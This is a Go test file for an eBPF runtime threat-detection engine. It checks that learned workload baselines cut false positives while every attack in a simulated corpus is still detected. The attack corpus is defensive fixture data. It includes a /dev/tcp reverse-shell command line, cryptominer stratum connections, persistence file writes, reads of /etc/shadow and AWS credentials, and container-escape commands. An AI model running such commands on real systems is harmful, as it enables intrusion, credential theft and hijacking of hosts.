package ebpf

import (
	"reflect"
	"strings"
	"testing"
	"time"

	"github.com/lilfrogdev/vulnfrog/internal/models"
)

const w9Workspace = "ws-w9-holdout"

type w9Workload struct {
	hostID        string
	namespace     string
	podName       string
	containerName string
	containerID   string
	imageDigest   string
}

func (w w9Workload) event(kind string) models.RuntimeEvent {
	return models.RuntimeEvent{
		WorkspaceID: w9Workspace, HostID: w.hostID, Hostname: w.hostID,
		Kind: kind, UID: 1000,
		PodNamespace: w.namespace, PodName: w.podName,
		ContainerName: w.containerName, ContainerID: w.containerID, ImageDigest: w.imageDigest,
	}
}

type w9TimedEvent struct {
	at  time.Time
	evt models.RuntimeEvent
}

func w9CleanWorkloads(rotated bool) []w9Workload {
	if !rotated {
		return []w9Workload{
			{"w9-ci-node", "ci", "ci-runner-7f8d9c6b5-xk2p9", "runner", strings.Repeat("a", 64), "registry.example/ci-runner@sha256:" + strings.Repeat("1", 64)},
			{"w9-edge-node", "prod", "edge-proxy-6f7b8c9d5-ab12c", "edge-nginx", strings.Repeat("b", 64), "registry.example/edge-proxy@sha256:" + strings.Repeat("2", 64)},
			{"w9-dev-node", "dev", "dev-tools-5d6e7f8a9-xy34z", "dev-tools", strings.Repeat("c", 64), "registry.example/dev-tools@sha256:" + strings.Repeat("3", 64)},
		}
	}
	return []w9Workload{
		{"w9-ci-node", "ci", "ci-runner-5c6d7e8f9-abc12", "runner", strings.Repeat("d", 64), "registry.example/ci-runner@sha256:" + strings.Repeat("4", 64)},
		{"w9-edge-node", "prod", "edge-proxy-4a5b6c7d8-def34", "edge-nginx", strings.Repeat("e", 64), "registry.example/edge-proxy@sha256:" + strings.Repeat("5", 64)},
		{"w9-dev-node", "dev", "dev-tools-2c3d4e5f6-gh56j", "dev-tools", strings.Repeat("f", 64), "registry.example/dev-tools@sha256:" + strings.Repeat("6", 64)},
	}
}

func w9BaseTime() time.Time {
	return time.Date(2026, 3, 1, 0, 0, 0, 0, time.UTC)
}

func w9CICleanEvents(w w9Workload, start time.Time) []w9TimedEvent {
	probes := []struct{ comm, exe string }{
		{"whoami", "/usr/bin/whoami"}, {"id", "/usr/bin/id"}, {"uname", "/usr/bin/uname"},
		{"ip", "/usr/sbin/ip"}, {"ss", "/usr/bin/ss"}, {"ps", "/usr/bin/ps"},
		{"env", "/usr/bin/env"}, {"find", "/usr/bin/find"},
	}
	steps := []struct{ comm, exe, args string }{
		{"bash", "/bin/bash", "bash /usr/local/bin/ci-build.sh"},
		{"bash", "/bin/bash", "bash /usr/local/bin/ci-build.sh"},
		{"bash", "/bin/bash", "bash /usr/local/bin/ci-build.sh"},
		{"python3", "/usr/bin/python3", "python3 /usr/local/bin/deploy.py"},
		{"python3", "/usr/bin/python3", "python3 /usr/local/bin/deploy.py"},
		{"python3", "/usr/bin/python3", "python3 /usr/local/bin/deploy.py"},
		{"curl", "/usr/bin/curl", "curl -fsSL https://registry.internal/artifacts"},
		{"curl", "/usr/bin/curl", "curl -fsSL https://registry.internal/artifacts"},
		{"curl", "/usr/bin/curl", "curl -fsSL https://registry.internal/artifacts"},
		{"curl", "/usr/bin/curl", "curl -fsSL https://registry.internal/artifacts"},
	}
	var out []w9TimedEvent
	for round := 0; round < 3; round++ {
		rs := start.Add(time.Duration(round) * 12 * time.Hour)
		for i, p := range probes {
			evt := w.event(models.RuntimeKindExec)
			evt.Comm, evt.Exe, evt.Args = p.comm, p.exe, p.comm
			out = append(out, w9TimedEvent{at: rs.Add(time.Duration(i) * time.Second), evt: evt})
		}
		es := rs.Add(time.Hour)
		for i, s := range steps {
			evt := w.event(models.RuntimeKindExec)
			evt.Comm, evt.Exe, evt.Args = s.comm, s.exe, s.args
			out = append(out, w9TimedEvent{at: es.Add(time.Duration(i) * time.Second), evt: evt})
		}
		ns := rs.Add(2 * time.Hour)
		dns := w.event(models.RuntimeKindNetConnect)
		dns.Comm, dns.Exe, dns.DestIP, dns.DestPort = "curl", "/usr/bin/curl", "198.51.100.53", 53
		out = append(out, w9TimedEvent{at: ns, evt: dns})
		https := w.event(models.RuntimeKindNetConnect)
		https.Comm, https.Exe, https.DestIP, https.DestPort = "curl", "/usr/bin/curl", "203.0.113.10", 443
		out = append(out, w9TimedEvent{at: ns.Add(time.Second), evt: https})
	}
	return out
}

func w9EdgeCleanEvents(w w9Workload, start time.Time) []w9TimedEvent {
	var out []w9TimedEvent
	for round := 0; round < 3; round++ {
		rs := start.Add(time.Duration(round) * 12 * time.Hour)
		for i := 0; i < 20; i++ {
			at := rs.Add(time.Duration(i) * time.Second)
			if i%2 == 0 {
				evt := w.event(models.RuntimeKindExec)
				evt.Comm, evt.Exe, evt.Args = "nginx", "/usr/sbin/nginx", "/usr/sbin/nginx -g daemon off;"
				out = append(out, w9TimedEvent{at: at, evt: evt})
				continue
			}
			evt := w.event(models.RuntimeKindNetConnect)
			evt.Comm, evt.Exe, evt.DestIP, evt.DestPort = "nginx", "/usr/sbin/nginx", "203.0.113.20", 443
			out = append(out, w9TimedEvent{at: at, evt: evt})
		}
	}
	return out
}

func w9DevCleanEvents(w w9Workload, start time.Time) []w9TimedEvent {
	var out []w9TimedEvent
	for round := 0; round < 3; round++ {
		rs := start.Add(time.Duration(round) * 12 * time.Hour)
		for i := 0; i < 20; i++ {
			evt := w.event(models.RuntimeKindExec)
			evt.Comm, evt.Exe, evt.Args = "python3", "/usr/bin/python3", "python3 /opt/dev-tools/server.py"
			out = append(out, w9TimedEvent{at: rs.Add(time.Duration(i) * time.Second), evt: evt})
		}
		for i := 0; i < 3; i++ {
			evt := w.event(models.RuntimeKindNetBind)
			evt.Comm, evt.Exe, evt.DestIP, evt.DestPort = "python3", "/usr/bin/python3", "0.0.0.0", 8080
			out = append(out, w9TimedEvent{at: rs.Add(time.Duration(20+i) * time.Second), evt: evt})
		}
	}
	return out
}

func w9CleanTrace(workloads []w9Workload, start time.Time) []w9TimedEvent {
	var out []w9TimedEvent
	out = append(out, w9CICleanEvents(workloads[0], start)...)
	out = append(out, w9EdgeCleanEvents(workloads[1], start)...)
	out = append(out, w9DevCleanEvents(workloads[2], start)...)
	return out
}

type w9ProcessResult struct {
	RawRuleIDs         []string
	EmittedRuleIDs     []string
	SuppressedRuleIDs  []string
	BehavioralAlerts   []BehavioralAlert
	PrimaryMatch       DetectionMatch
	PrimaryMatched     bool
	Baseline           BaselineEvalResult
	Deviation          *DetectionMatch
	DeviationEscalated bool
	ProfileModified    bool
}

type w9TraceResult struct {
	Raw             []string
	Emitted         []string
	Suppressed      []string
	Results         []w9ProcessResult
	Deviations      int
	ProfileModified bool
	Poisoned        bool
}

type w9Hub struct {
	behavioral  *BehavioralEngine
	baseline    *BaselineEngine
	cfg         BaselineConfig
	workspace   string
	profiles    map[string]*models.EBPFBaseline
	canaries    []string
	allowlist   []string
	useBaseline bool
}

func w9NewHub(cfg BaselineConfig, canaries []string) *w9Hub {
	return &w9Hub{
		behavioral:  NewBehavioralEngine(),
		baseline:    NewBaselineEngine(cfg),
		cfg:         cfg.Normalized(),
		workspace:   w9Workspace,
		profiles:    make(map[string]*models.EBPFBaseline),
		canaries:    canaries,
		useBaseline: true,
	}
}

func w9AppendUnique(dst []string, id string) []string {
	if id == "" {
		return dst
	}
	for _, existing := range dst {
		if existing == id {
			return dst
		}
	}
	return append(dst, id)
}

func w9HasRule(rules []string, want string) bool {
	for _, rule := range rules {
		if rule == want {
			return true
		}
	}
	return false
}

func w9RuleSet(rules []string) map[string]struct{} {
	set := make(map[string]struct{}, len(rules))
	for _, rule := range rules {
		set[rule] = struct{}{}
	}
	return set
}

func w9ProfileKey(evt *models.RuntimeEvent) string {
	key, _ := NormalizeWorkloadKey(evt)
	return evt.WorkspaceID + "|" + evt.HostID + "|" + key
}

func (h *w9Hub) Process(evt models.RuntimeEvent, now time.Time) w9ProcessResult {
	if evt.WorkspaceID == "" {
		evt.WorkspaceID = h.workspace
	}
	if evt.SensorMode == "" {
		evt.SensorMode = models.RuntimeModeCoreEBPF
	}
	evt.Timestamp = now
	canaryMatch, _, isCanary := EvaluateCanaryAccess(&evt, h.canaries)
	var primary DetectionMatch
	var matched bool
	if isCanary {
		primary, matched = canaryMatch, true
	} else {
		primary, matched = EvaluateEventWithAllowlist(&evt, h.allowlist)
	}
	if !matched {
		evt.RuleID = ""
		evt.RuleTitle = ""
		evt.MITRETechnique = ""
		evt.Severity = models.SeverityInfo
	}
	allMatches := EvaluateAllMatchesWithAllowlist(&evt, h.allowlist)
	if isCanary && !w9HasRuleMatch(allMatches, canaryMatch.RuleID) {
		allMatches = append([]DetectionMatch{canaryMatch}, allMatches...)
	}
	if matched && !w9HasRuleMatch(allMatches, primary.RuleID) {
		allMatches = append([]DetectionMatch{primary}, allMatches...)
	}
	behavioralAlerts := h.behavioral.ObserveRuntime(evt.HostID, evt, h.allowlist, h.canaries, now)
	matches := append([]DetectionMatch(nil), allMatches...)
	for _, alert := range behavioralAlerts {
		matches = append(matches, alert.Match)
	}
	suppressed := make(map[string]bool)
	var r BaselineEvalResult
	if h.useBaseline {
		key := w9ProfileKey(&evt)
		r = h.baseline.ObserveEvent(h.profiles[key], &evt, matches, now)
		if r.ProfileModified {
			h.profiles[key] = CloneEBPFBaseline(r.Profile)
		}
		for _, id := range r.SuppressedRuleIDs {
			suppressed[id] = true
		}
	}
	var raw []string
	if matched {
		raw = w9AppendUnique(raw, primary.RuleID)
	}
	for _, m := range allMatches {
		raw = w9AppendUnique(raw, m.RuleID)
	}
	for _, alert := range behavioralAlerts {
		raw = w9AppendUnique(raw, alert.Match.RuleID)
	}
	var emitted []string
	for _, id := range raw {
		if !suppressed[id] {
			emitted = append(emitted, id)
		}
	}
	var deviation *DetectionMatch
	if h.useBaseline && r.Deviation != nil {
		copied := *r.Deviation
		deviation = &copied
		emitted = w9AppendUnique(emitted, copied.RuleID)
	}
	return w9ProcessResult{
		RawRuleIDs: raw, EmittedRuleIDs: emitted, SuppressedRuleIDs: append([]string(nil), r.SuppressedRuleIDs...),
		BehavioralAlerts: behavioralAlerts, PrimaryMatch: primary, PrimaryMatched: matched,
		Baseline: r, Deviation: deviation, DeviationEscalated: r.DeviationEscalated, ProfileModified: r.ProfileModified,
	}
}

func w9HasRuleMatch(matches []DetectionMatch, want string) bool {
	for _, match := range matches {
		if match.RuleID == want {
			return true
		}
	}
	return false
}

func (h *w9Hub) Run(events []w9TimedEvent) w9TraceResult {
	var out w9TraceResult
	for _, event := range events {
		r := h.Process(event.evt, event.at)
		out.Raw = append(out.Raw, r.RawRuleIDs...)
		out.Emitted = append(out.Emitted, r.EmittedRuleIDs...)
		out.Suppressed = append(out.Suppressed, r.SuppressedRuleIDs...)
		out.Results = append(out.Results, r)
		if r.Deviation != nil {
			out.Deviations++
		}
		if r.ProfileModified {
			out.ProfileModified = true
		}
		if r.Baseline.PoisonedEvent {
			out.Poisoned = true
		}
	}
	return out
}

func w9CloneProfiles(src map[string]*models.EBPFBaseline) map[string]*models.EBPFBaseline {
	out := make(map[string]*models.EBPFBaseline, len(src))
	for key, profile := range src {
		out[key] = CloneEBPFBaseline(profile)
	}
	return out
}

func w9SetProfileStatus(profiles map[string]*models.EBPFBaseline, status models.EBPFBaselineStatus, at time.Time, actor string) map[string]*models.EBPFBaseline {
	out := make(map[string]*models.EBPFBaseline, len(profiles))
	for key, profile := range profiles {
		cloned := CloneEBPFBaseline(profile)
		cloned.Status = status
		tm := at
		switch status {
		case models.EBPFBaselineStatusActive:
			cloned.PromotedAt = &tm
			cloned.PromotedBy = actor
		case models.EBPFBaselineStatusFrozen:
			cloned.FrozenAt = &tm
			cloned.FrozenBy = actor
		}
		out[key] = cloned
	}
	return out
}

func w9LearnCleanProfiles(t *testing.T, cfg BaselineConfig) (*w9Hub, []w9Workload) {
	t.Helper()
	workloads := w9CleanWorkloads(false)
	hub := w9NewHub(cfg, nil)
	hub.Run(w9CleanTrace(workloads, w9BaseTime()))
	if len(hub.profiles) != len(workloads) {
		t.Fatalf("learned profiles = %d, want %d", len(hub.profiles), len(workloads))
	}
	return hub, workloads
}

func w9RequireNoFamilies(t *testing.T, label string, rules []string) {
	t.Helper()
	set := w9RuleSet(rules)
	for _, family := range []string{RuleAgenticReconBurst, RuleAgenticExploitLoop, RuleSuspiciousDNS, RuleSuspiciousOutbound, RuleUnexpectedBind} {
		if _, ok := set[family]; !ok {
			t.Errorf("%s missing noisy rule family %s from %v", label, family, rules)
		}
	}
}

func TestW9HoldoutCleanWorkloadFPReduction(t *testing.T) {
	cfg := (BaselineConfig{}).Normalized()
	families := []string{RuleAgenticReconBurst, RuleAgenticExploitLoop, RuleSuspiciousDNS, RuleSuspiciousOutbound, RuleUnexpectedBind}
	base := w9BaseTime()

	unbaselined := w9NewHub(cfg, nil)
	unbaselined.useBaseline = false
	unseenWorkloads := w9CleanWorkloads(true)
	phaseA := unbaselined.Run(w9CleanTrace(unseenWorkloads, base))
	if len(phaseA.Emitted) == 0 {
		t.Fatal("unbaselined clean holdout produced zero detections")
	}
	if len(phaseA.Suppressed) != 0 {
		t.Fatalf("unbaselined clean holdout suppressed rules: %v", phaseA.Suppressed)
	}
	w9RequireNoFamilies(t, "phase A", phaseA.Emitted)
	if w9HasRule(phaseA.Emitted, RuleAgenticAttackChain) {
		t.Fatal("clean holdout trace formed a critical attack chain")
	}

	hub, workloads := w9LearnCleanProfiles(t, cfg)
	for key, profile := range hub.profiles {
		if profile.Status != models.EBPFBaselineStatusCandidate {
			t.Fatalf("profile %s status = %s, want candidate", key, profile.Status)
		}
		if profile.Poisoned || profile.CriticalAlertCount != 0 {
			t.Fatalf("profile %s poisoned=%v critical=%d", key, profile.Poisoned, profile.CriticalAlertCount)
		}
		if profile.ObservationCount < cfg.MinObservations || profile.ObservedSpan() < cfg.MinLearningWindow {
			t.Fatalf("profile %s observations=%d span=%s", key, profile.ObservationCount, profile.ObservedSpan())
		}
		if err := CanPromoteEBPFBaseline(profile, cfg); err != nil {
			t.Fatalf("profile %s cannot promote: %v", key, err)
		}
	}
	for _, w := range workloads {
		evt := w.event(models.RuntimeKindExec)
		if _, ok := hub.profiles[w9ProfileKey(&evt)]; !ok {
			t.Fatalf("missing learned profile for workload %+v", w)
		}
	}
	for _, w := range unseenWorkloads {
		rotated := w.event(models.RuntimeKindExec)
		rotKey, _ := NormalizeWorkloadKey(&rotated)
		found := false
		for _, candidate := range workloads {
			baseEvt := candidate.event(models.RuntimeKindExec)
			baseKey, _ := NormalizeWorkloadKey(&baseEvt)
			if candidate.hostID == w.hostID && baseKey == rotKey {
				found = true
			}
		}
		if !found {
			t.Fatalf("rotated workload %+v did not normalize to learned key", w)
		}
	}

	activeTime := base.Add(48 * time.Hour)
	activeProfiles := w9SetProfileStatus(hub.profiles, models.EBPFBaselineStatusActive, activeTime, "w9-owner")
	activeHub := w9NewHub(cfg, nil)
	activeHub.profiles = w9CloneProfiles(activeProfiles)
	phaseActive := activeHub.Run(w9CleanTrace(unseenWorkloads, activeTime))
	if len(phaseActive.Emitted) != 0 || phaseActive.Deviations != 0 {
		t.Fatalf("active baseline clean holdout emitted=%v deviations=%d", phaseActive.Emitted, phaseActive.Deviations)
	}
	for _, family := range families {
		if !w9HasRule(phaseActive.Raw, family) {
			t.Errorf("active holdout did not exercise raw rule %s", family)
		}
		if !w9HasRule(phaseActive.Suppressed, family) {
			t.Errorf("active baseline did not suppress rule %s", family)
		}
	}
	if phaseActive.Poisoned {
		t.Fatal("active clean holdout poisoned profile")
	}

	frozenTime := activeTime.Add(24 * time.Hour)
	frozenProfiles := w9SetProfileStatus(activeHub.profiles, models.EBPFBaselineStatusFrozen, frozenTime, "w9-admin")
	frozenSnapshot := w9CloneProfiles(frozenProfiles)
	frozenHub := w9NewHub(cfg, nil)
	frozenHub.profiles = w9CloneProfiles(frozenProfiles)
	phaseFrozen := frozenHub.Run(w9CleanTrace(unseenWorkloads, frozenTime))
	if len(phaseFrozen.Emitted) != 0 || phaseFrozen.Deviations != 0 {
		t.Fatalf("frozen baseline clean holdout emitted=%v deviations=%d", phaseFrozen.Emitted, phaseFrozen.Deviations)
	}
	for _, family := range families {
		if !w9HasRule(phaseFrozen.Raw, family) {
			t.Errorf("frozen holdout did not exercise raw rule %s", family)
		}
		if !w9HasRule(phaseFrozen.Suppressed, family) {
			t.Errorf("frozen baseline did not suppress rule %s", family)
		}
	}
	if phaseFrozen.ProfileModified {
		t.Fatal("frozen baseline profile was modified during clean holdout")
	}
	if !reflect.DeepEqual(frozenHub.profiles, frozenSnapshot) {
		t.Fatal("frozen baseline profiles changed during clean holdout")
	}
}

type w9CorpusCase struct {
	name              string
	workload          w9Workload
	events            []models.RuntimeEvent
	wantRules         []string
	wantHighDeviation bool
}

func w9AttackEvent(w w9Workload, kind string) models.RuntimeEvent {
	return w.event(kind)
}

func w9CorpusCases(workloads []w9Workload) []w9CorpusCase {
	ci, edge, dev := workloads[0], workloads[1], workloads[2]
	memfdHelian := w9AttackEvent(ci, models.RuntimeKindExec)
	memfdHelian.Comm, memfdHelian.Exe, memfdHelian.Args = "bash", "/memfd:helian", "helian"
	memfdXmrig := w9AttackEvent(ci, models.RuntimeKindExec)
	memfdXmrig.Comm, memfdXmrig.Exe = "bash", "/memfd:xmrig"
	kworker := w9AttackEvent(ci, models.RuntimeKindExec)
	kworker.Comm, kworker.Exe, kworker.PID, kworker.PPID = "[kworker/u16:2]", "/var/lib/.kworkerd/guard", 9001, 1
	redisMasq := w9AttackEvent(ci, models.RuntimeKindNetConnect)
	redisMasq.Comm, redisMasq.Exe, redisMasq.DestIP, redisMasq.DestPort = "redis-server", "/memfd:xmrig", "185.220.101.47", 9001

	var cases []w9CorpusCase
	cases = append(cases,
		w9CorpusCase{"helian fileless memfd helian", ci, []models.RuntimeEvent{memfdHelian}, []string{RuleMemfdExec}, false},
		w9CorpusCase{"helian fileless memfd xmrig", ci, []models.RuntimeEvent{memfdXmrig}, []string{RuleMemfdExec}, false},
		w9CorpusCase{"helian kworker masquerade", ci, []models.RuntimeEvent{kworker}, []string{RuleProcessMasquerade}, false},
		w9CorpusCase{"helian redis masquerade", ci, []models.RuntimeEvent{redisMasq}, []string{RuleProcessMasquerade}, false},
	)
	for _, path := range []string{"/etc/ld.so.preload", "/etc/cron.d/helian", "/etc/crontab", "/etc/rc.local", "/etc/systemd/system/helian.service"} {
		evt := w9AttackEvent(ci, models.RuntimeKindFileOpen)
		evt.Comm, evt.Exe, evt.FilePath, evt.OpenFlags = "sh", "/bin/sh", path, OpenFlagWrOnly|OpenFlagCreat
		cases = append(cases, w9CorpusCase{"helian persistence " + path, ci, []models.RuntimeEvent{evt}, []string{RulePreloadPersistence}, false})
	}
	for _, port := range []uint16{3333, 4444, 5555, 14433, 14444, 45700} {
		evt := w9AttackEvent(ci, models.RuntimeKindNetConnect)
		evt.Comm, evt.Exe, evt.DestIP, evt.DestPort = "worker", "/tmp/worker", "185.220.101.47", port
		evt.Args = "xmrig stratum+tcp://pool.example:" + itoaW9(port)
		cases = append(cases, w9CorpusCase{"helian crypto stratum " + itoaW9(port), ci, []models.RuntimeEvent{evt}, []string{RuleCryptoMiner}, false})
	}
	for _, port := range []uint16{9001, 9030} {
		for _, exe := range []string{"/tmp/proxy", "/memfd:xmrig"} {
			evt := w9AttackEvent(ci, models.RuntimeKindNetConnect)
			evt.Comm, evt.Exe, evt.DestIP, evt.DestPort = "proxy", exe, "185.220.101.47", port
			cases = append(cases, w9CorpusCase{"helian tor " + exe + " port " + itoaW9(port), ci, []models.RuntimeEvent{evt}, []string{RuleSuspiciousOutbound}, false})
		}
	}
	chainFileless := w9AttackEvent(ci, models.RuntimeKindExec)
	chainFileless.Comm, chainFileless.Exe = "bash", "/memfd:helian"
	chainOutbound := w9AttackEvent(ci, models.RuntimeKindNetConnect)
	chainOutbound.Comm, chainOutbound.Exe, chainOutbound.DestIP, chainOutbound.DestPort = "proxy", "/tmp/proxy", "185.220.101.47", 9001
	cases = append(cases, w9CorpusCase{"helian two stage attack chain", ci, []models.RuntimeEvent{chainFileless, chainOutbound}, []string{RuleAgenticAttackChain}, false})

	canary := w9AttackEvent(ci, models.RuntimeKindFileOpen)
	canary.Comm, canary.Exe, canary.FilePath = "cat", "/usr/bin/cat", "/root/.aws/credentials"
	cases = append(cases, w9CorpusCase{"canary trap access", ci, []models.RuntimeEvent{canary}, []string{RuleCanaryAccess}, false})

	reverse := w9AttackEvent(ci, models.RuntimeKindExec)
	reverse.Comm, reverse.Exe, reverse.Args = "bash", "/bin/bash", "bash -i >& /dev/tcp/185.220.101.47/4444 0>&1"
	cases = append(cases, w9CorpusCase{"reverse shell", ci, []models.RuntimeEvent{reverse}, []string{RuleReverseShell}, false})

	nsenter := w9AttackEvent(ci, models.RuntimeKindExec)
	nsenter.Comm, nsenter.Exe, nsenter.Args = "nsenter", "/usr/bin/nsenter", "nsenter -t 1 -m -u -i -n -p"
	cases = append(cases, w9CorpusCase{"container escape nsenter", ci, []models.RuntimeEvent{nsenter}, []string{RuleContainerEscape}, false})
	dockerSock := w9AttackEvent(ci, models.RuntimeKindFileOpen)
	dockerSock.Comm, dockerSock.Exe, dockerSock.FilePath = "docker", "/usr/bin/docker", "/var/run/docker.sock"
	cases = append(cases, w9CorpusCase{"container escape docker sock", ci, []models.RuntimeEvent{dockerSock}, []string{RuleContainerEscape}, false})

	for _, tool := range []struct{ comm, exe string }{
		{"nmap", "/usr/bin/nmap"}, {"linpeas", "/tmp/linpeas.sh"}, {"chisel", "/tmp/chisel"}, {"sliver", "/tmp/sliver"}, {"artex", "/tmp/artex"},
	} {
		evt := w9AttackEvent(ci, models.RuntimeKindExec)
		evt.Comm, evt.Exe = tool.comm, tool.exe
		cases = append(cases, w9CorpusCase{"offensive tooling " + tool.comm, ci, []models.RuntimeEvent{evt}, []string{RuleOffensiveTooling}, false})
	}

	shadow := w9AttackEvent(ci, models.RuntimeKindFileOpen)
	shadow.Comm, shadow.Exe, shadow.FilePath = "cat", "/usr/bin/cat", "/etc/shadow"
	cases = append(cases, w9CorpusCase{"credential access shadow", ci, []models.RuntimeEvent{shadow}, []string{RuleCredentialAccess}, false})

	privEsc := w9AttackEvent(dev, models.RuntimeKindPrivEsc)
	privEsc.Comm, privEsc.Exe, privEsc.UID = "python3", "/usr/bin/python3", 0
	cases = append(cases, w9CorpusCase{"unexpected privesc", dev, []models.RuntimeEvent{privEsc}, []string{RuleUnexpectedPrivEsc}, false})

	for _, hijack := range []struct {
		name string
		exe  string
		del  bool
	}{
		{"untrusted tmp nginx hijack", "/tmp/nginx", false},
		{"deleted nginx hijack", "/usr/sbin/nginx (deleted)", true},
	} {
		evt := w9AttackEvent(edge, models.RuntimeKindNetConnect)
		evt.Comm, evt.Exe, evt.ExeDeleted, evt.DestIP, evt.DestPort = "nginx", hijack.exe, hijack.del, "198.51.100.10", 443
		cases = append(cases, w9CorpusCase{hijack.name, edge, []models.RuntimeEvent{evt}, []string{RuleSuspiciousOutbound}, true})
	}
	return cases
}

func itoaW9(v uint16) string {
	if v == 0 {
		return "0"
	}
	var buf [5]byte
	i := len(buf)
	for v > 0 {
		i--
		buf[i] = byte('0' + v%10)
		v /= 10
	}
	return string(buf[i:])
}

func TestW9HoldoutHelianAndOffensiveZeroRecallLoss(t *testing.T) {
	cfg := BaselineConfig{}
	baseHub, workloads := w9LearnCleanProfiles(t, cfg)
	activeTime := w9BaseTime().Add(48 * time.Hour)
	activeProfiles := w9SetProfileStatus(baseHub.profiles, models.EBPFBaselineStatusActive, activeTime, "w9-owner")
	frozenProfiles := w9SetProfileStatus(activeProfiles, models.EBPFBaselineStatusFrozen, activeTime.Add(time.Hour), "w9-admin")
	cases := w9CorpusCases(workloads)

	for _, state := range []struct {
		name     string
		status   models.EBPFBaselineStatus
		profiles map[string]*models.EBPFBaseline
	}{
		{"active", models.EBPFBaselineStatusActive, activeProfiles},
		{"frozen", models.EBPFBaselineStatusFrozen, frozenProfiles},
	} {
		t.Run(state.name, func(t *testing.T) {
			total, rawDetected, detected, suppressed := 0, 0, 0, 0
			var suppressedAll []string
			for caseIndex, tc := range cases {
				hub := w9NewHub(cfg, []string{"/root/.aws/credentials"})
				hub.profiles = w9CloneProfiles(state.profiles)
				start := activeTime.Add(time.Duration(caseIndex+1) * time.Hour)
				for _, profile := range hub.profiles {
					if profile.Status != state.status {
						t.Fatalf("case %s baseline status = %s, want %s", tc.name, profile.Status, state.status)
					}
				}
				evtKey := tc.workload.event(models.RuntimeKindExec)
				if _, ok := hub.profiles[w9ProfileKey(&evtKey)]; !ok {
					t.Fatalf("case %s not inside a promoted workload", tc.name)
				}
				var rawAll, emittedAll, suppressedPerCase []string
				foundHighDeviation := false
				for i, evt := range tc.events {
					res := hub.Process(evt, start.Add(time.Duration(i)*time.Second))
					rawAll = append(rawAll, res.RawRuleIDs...)
					emittedAll = append(emittedAll, res.EmittedRuleIDs...)
					suppressedPerCase = append(suppressedPerCase, res.SuppressedRuleIDs...)
					suppressedAll = append(suppressedAll, res.SuppressedRuleIDs...)
					if res.Deviation != nil && res.Deviation.RuleID == RuleBaselineDeviation &&
						res.Deviation.Severity == models.SeverityHigh && res.DeviationEscalated {
						foundHighDeviation = true
					}
					if state.status == models.EBPFBaselineStatusFrozen && res.ProfileModified {
						t.Fatalf("case %s mutated frozen profile", tc.name)
					}
				}
				for _, want := range tc.wantRules {
					total++
					if w9HasRule(rawAll, want) {
						rawDetected++
					}
					if w9HasRule(emittedAll, want) {
						detected++
					}
					if w9HasRule(suppressedPerCase, want) {
						suppressed++
					}
				}
				if tc.wantHighDeviation && !foundHighDeviation {
					t.Errorf("case %s missing escalated HIGH %s (emitted=%v)", tc.name, RuleBaselineDeviation, emittedAll)
				}
			}
			if rawDetected != total {
				t.Fatalf("raw corpus detections = %d, want %d", rawDetected, total)
			}
			if detected != total || suppressed != 0 {
				t.Fatalf("holdout recall detected=%d total=%d suppressed=%d", detected, total, suppressed)
			}
			if len(suppressedAll) != 0 {
				t.Fatalf("holdout suppressed rules: %v", suppressedAll)
			}
		})
	}
}

func TestW9HoldoutActiveBaselineDriftEscalation(t *testing.T) {
	cfg := BaselineConfig{}
	baseHub, workloads := w9LearnCleanProfiles(t, cfg)
	ci, edge := workloads[0], workloads[1]
	activeTime := w9BaseTime().Add(48 * time.Hour)
	activeProfiles := w9SetProfileStatus(baseHub.profiles, models.EBPFBaselineStatusActive, activeTime, "w9-owner")
	frozenProfiles := w9SetProfileStatus(activeProfiles, models.EBPFBaselineStatusFrozen, activeTime.Add(time.Hour), "w9-admin")

	runDrift := func(t *testing.T, profiles map[string]*models.EBPFBaseline, evt models.RuntimeEvent) w9ProcessResult {
		t.Helper()
		hub := w9NewHub(cfg, nil)
		hub.profiles = w9CloneProfiles(profiles)
		return hub.Process(evt, activeTime.Add(2*time.Hour))
	}

	for _, state := range []struct {
		name     string
		profiles map[string]*models.EBPFBaseline
	}{
		{"active", activeProfiles},
		{"frozen", frozenProfiles},
	} {
		t.Run(state.name, func(t *testing.T) {
			for _, tc := range []struct {
				name string
				comm string
				exe  string
			}{
				{"trusted unseen socat", "socat", "/usr/bin/socat"},
				{"trusted unseen ruby", "ruby", "/usr/bin/ruby"},
			} {
				evt := ci.event(models.RuntimeKindExec)
				evt.Comm, evt.Exe = tc.comm, tc.exe
				res := runDrift(t, state.profiles, evt)
				if res.Baseline.Deviation == nil || res.Baseline.Deviation.RuleID != RuleBaselineDeviation ||
					res.Baseline.Deviation.Severity != models.SeverityMedium || res.DeviationEscalated ||
					res.Baseline.DeviationKind != "process" {
					t.Errorf("%s deviation = %+v kind=%s escalated=%v", tc.name, res.Baseline.Deviation, res.Baseline.DeviationKind, res.DeviationEscalated)
				}
			}

			for _, tc := range []struct {
				name string
				comm string
				exe  string
				del  bool
			}{
				{"untrusted tmp dropper", "dropper", "/tmp/dropper", false},
				{"untrusted hidden agent", "agent", "/var/lib/.hidden/agent", false},
				{"untrusted dev shm run", "run", "/dev/shm/run", false},
				{"deleted socat", "socat", "/usr/bin/socat", true},
			} {
				evt := ci.event(models.RuntimeKindExec)
				evt.Comm, evt.Exe, evt.ExeDeleted = tc.comm, tc.exe, tc.del
				res := runDrift(t, state.profiles, evt)
				if res.Baseline.Deviation == nil || res.Baseline.Deviation.RuleID != RuleBaselineDeviation ||
					res.Baseline.Deviation.Severity != models.SeverityHigh || !res.DeviationEscalated ||
					res.Baseline.DeviationKind != "process" {
					t.Errorf("%s deviation = %+v kind=%s escalated=%v", tc.name, res.Baseline.Deviation, res.Baseline.DeviationKind, res.DeviationEscalated)
				}
			}

			for _, tc := range []struct {
				name     string
				exe      string
				del      bool
				severity models.Severity
				escalate bool
			}{
				{"trusted unseen public port", "/usr/sbin/nginx", false, models.SeverityMedium, false},
				{"untrusted unseen public port", "/tmp/nginx", false, models.SeverityHigh, true},
				{"deleted unseen public port", "/usr/sbin/nginx (deleted)", true, models.SeverityHigh, true},
			} {
				evt := edge.event(models.RuntimeKindNetConnect)
				evt.Comm, evt.Exe, evt.ExeDeleted, evt.DestIP, evt.DestPort = "nginx", tc.exe, tc.del, "198.51.100.10", 8443
				res := runDrift(t, state.profiles, evt)
				if res.Baseline.Deviation == nil || res.Baseline.Deviation.RuleID != RuleBaselineDeviation ||
					res.Baseline.Deviation.Severity != tc.severity || res.DeviationEscalated != tc.escalate ||
					res.Baseline.DeviationKind != "egress" {
					t.Errorf("%s deviation = %+v kind=%s escalated=%v", tc.name, res.Baseline.Deviation, res.Baseline.DeviationKind, res.DeviationEscalated)
				}
				if res.Baseline.DeviationEvidence["dst_port"] != uint16(8443) || res.Baseline.DeviationEvidence["dst_scope"] != "public" {
					t.Errorf("%s deviation evidence = %v", tc.name, res.Baseline.DeviationEvidence)
				}
			}

